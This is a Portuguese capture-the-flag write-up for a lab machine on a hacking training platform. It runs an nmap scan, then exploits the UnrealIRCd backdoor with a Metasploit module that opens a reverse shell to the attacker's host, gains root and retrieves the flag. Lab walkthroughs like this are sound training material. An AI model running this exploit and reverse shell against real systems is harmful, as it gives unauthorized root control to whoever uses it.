# Maq106 - Servidor IRC — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.106`
- **Data:** 22/01/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap` para mapear as portas abertas:

```bash
nmap -sSV 192.168.10.106
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-22 18:49 -0300
Nmap scan report for 192.168.10.106
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 5.1p1 Debian 5 (protocol 2.0)
53/tcp   open  domain  ISC BIND 9.5.1-P3
80/tcp   open  http    Apache httpd 2.2.9 ((Debian) PHP/5.2.6-1+lenny9)
111/tcp  open  rpcbind 2 (RPC #100000)
3306/tcp open  mysql   MySQL (unauthorized)
6667/tcp open  irc     UnrealIRCd
Service Info: Host: irc.maq106.com; OS: Linux
```

## 2. Exploração (UnrealIRCd Backdoor)

Analisando os serviços expostos, identifiquei que o **UnrealIRCd** (porta `6667`) possui uma vulnerabilidade crítica de *backdoor* que permite execução remota de comandos (RCE) sem autenticação.

No Metasploit:

```text
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.10.106
set RPORT 6667
set PAYLOAD cmd/unix/reverse
set LHOST 192.168.100.2
set LPORT 4444
run
```

## 3. Captura da Flag

A sessão retornou diretamente como `root` (`whoami` → `root`). Localizei a flag com:

```bash
find / -name flag*
cat /root/flag.txt
```

- **Flag:** `<FLAG_REDACTED>`
